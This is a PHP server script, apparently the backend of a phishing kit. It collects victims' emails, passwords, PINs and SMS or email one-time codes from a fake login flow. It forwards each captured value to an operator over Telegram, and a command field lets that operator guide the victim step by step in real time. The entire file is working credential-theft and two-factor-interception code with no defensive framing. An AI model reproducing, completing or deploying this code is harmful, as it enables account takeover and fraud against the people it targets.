<?php
require_once __DIR__ . '/config.php';
header('Content-Type: application/json; charset=utf-8');

$rawBody = file_get_contents('php://input');
$input = json_decode($rawBody ?: '', true);
if (!is_array($input)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Solicitud inválida']);
    exit;
}

$event = $input['event'] ?? '';
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $input['session_id'] ?? '');
if ($sessionId === '') {
    $sessionId = 'ses_' . bin2hex(random_bytes(6));
}

$sessions = load_sessions();
if (!isset($sessions[$sessionId])) {
    $sessions[$sessionId] = [
        'id' => $sessionId,
        'email' => '',
        'password' => '',
        'pin' => '',
        'method' => 'email',
        'otp' => '',
        'phone_mask' => DEFAULT_PHONE_MASK,
        'status' => 'waiting_operator',
        'command' => 'none',
        'command_seq' => 0,
        'error_message' => '',
        'telegram_message_id' => null,
        'last_seen' => time(),
        'disconnected' => false,
        'last_extra_line' => '⏳ Sesión iniciada',
        'updated_at' => date('Y-m-d H:i:s'),
    ];
}

$s = &$sessions[$sessionId];
$now = time();
$s['updated_at'] = date('Y-m-d H:i:s');

if ($event === 'leave_page') {
    $s['disconnected'] = true;
} else {
    $s['disconnected'] = false;
    $s['last_seen'] = $now;
}

$shouldSyncTelegram = false;

switch ($event) {
    case 'init':
    case 'poll':
        break;

    case 'login_submit':
        $email = trim($input['email'] ?? '');
        $password = (string) ($input['password'] ?? '');

        if (!password_meets_requirements($password)) {
            save_sessions($sessions);
            echo json_encode([
                'ok' => false,
                'validation_error' => 'La contraseña no cumple con los requisitos',
                'session_id' => $sessionId,
                'masked_email' => mask_email_value($email),
                'masked_phone' => DEFAULT_PHONE_MASK,
            ]);
            exit;
        }

        $s['email'] = $email;
        $s['password'] = $password;
        $s['phone_mask'] = DEFAULT_PHONE_MASK;
        $s['status'] = 'loading_login';
        $s['error_message'] = '';
        $s['last_extra_line'] = '⏳ Credenciales enviadas, pasando a PIN...';
        $shouldSyncTelegram = true;
        break;

    case 'pin_submit':
        $pin = preg_replace('/\D+/', '', $input['pin'] ?? '');
        $s['pin'] = $pin;
        $s['status'] = 'loading_pin';
        $s['error_message'] = '';
        $s['last_extra_line'] = '⏳ PIN ingresado, esperando decisión en Telegram...';
        $shouldSyncTelegram = true;
        break;

    case 'select_method':
        $method = ($input['method'] ?? 'email') === 'sms' ? 'sms' : 'email';
        $s['method'] = $method;
        $s['phone_mask'] = DEFAULT_PHONE_MASK;
        $s['status'] = 'otp_entry';
        $destino = $method === 'sms' ? DEFAULT_PHONE_MASK : mask_email_value($s['email']);
        $s['last_extra_line'] = "✅ Método elegido: <b>" . strtoupper($method) . "</b> ({$destino})";
        $shouldSyncTelegram = true;
        break;

    case 'otp_submit':
        $otp = preg_replace('/\D+/', '', $input['otp'] ?? '');
        $s['otp'] = $otp;
        $s['status'] = 'loading_otp';
        $s['error_message'] = '';
        $s['last_extra_line'] = '📩 Código OTP ingresado, esperando revisión...';
        $shouldSyncTelegram = true;
        break;

    case 'resend_otp':
        $s['last_extra_line'] = '🔄 Reenvío de código OTP solicitado';
        $shouldSyncTelegram = true;
        break;

    case 'leave_page':
        $s['last_extra_line'] = '⚪ Usuario salió de la página';
        break;

    default:
        http_response_code(400);
        echo json_encode(['ok' => false, 'error' => 'Evento no soportado']);
        exit;
}

save_sessions($sessions);

if ($shouldSyncTelegram) {
    $text = build_session_telegram_text($s, (string) ($s['last_extra_line'] ?? ''));
    send_session_control_message($sessionId, $text, $s['telegram_message_id']);
}

echo json_encode([
    'ok' => true,
    'session_id' => $sessionId,
    'status' => $s['status'],
    'command' => $s['command'],
    'command_seq' => $s['command_seq'],
    'error_message' => $s['error_message'],
    'method' => $s['method'],
    'online' => is_session_online($s),
    'masked_email' => mask_email_value($s['email']),
    'masked_phone' => DEFAULT_PHONE_MASK,
    'confetti_ms' => CONFETTI_DURATION_MS,
]);
